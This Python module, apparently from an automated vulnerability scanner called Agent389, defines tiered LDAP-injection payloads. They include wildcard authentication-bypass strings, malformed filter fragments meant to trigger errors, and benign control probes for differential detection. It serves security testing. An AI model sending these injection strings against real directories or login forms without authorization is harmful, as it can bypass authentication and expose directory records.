"""Agent389 v16 — core/payload_engine.py — tiered LDAP-injection payloads."""
from __future__ import annotations

from typing import List

from core.models import Payload, PayloadTier

# Boolean-TRUE payloads: LDAP wildcard/always-match constructs. Real-world
# equivalents of the classic "*" password-bypass and "(cn=*)" always-match
# substring patterns.
BOOLEAN_TRUE_PAYLOADS = ["*", "*)(&", "*))%00"]

# Boolean-FALSE payloads: syntactically similar but should NOT match/bypass,
# used as the paired probe for differential comparison.
BOOLEAN_FALSE_PAYLOADS = ["agent389_zzz_no_such_value_9f31"]

# Error-inducing payloads: unbalanced parens / malformed filter fragments
# that a naive filter-builder will pass straight to the LDAP layer,
# producing a parse/syntax error distinguishable from normal behavior.
ERROR_PAYLOADS = ["*)(uid=*", "(|(x=", ")(&", "*)(objectClass=*"]

# Tier 0: safe presence probe, should behave identically to a benign value —
# used as one arm of the FP-filter L1 benign-control check.
PROBE_PAYLOADS = ["agent389probe"]


def payloads_for_tier(tier: PayloadTier) -> List[Payload]:
    if tier == PayloadTier.T0_PROBE:
        return [Payload(v, tier, category="probe", technique="benign") for v in PROBE_PAYLOADS]
    if tier == PayloadTier.T1_BOOLEAN:
        out = [Payload(v, tier, category="boolean_true", technique="wildcard") for v in BOOLEAN_TRUE_PAYLOADS]
        out += [Payload(v, tier, category="boolean_false", technique="nonmatch") for v in BOOLEAN_FALSE_PAYLOADS]
        return out
    if tier == PayloadTier.T2_ERROR:
        return [Payload(v, tier, category="error", technique="syntax_break") for v in ERROR_PAYLOADS]
    return []
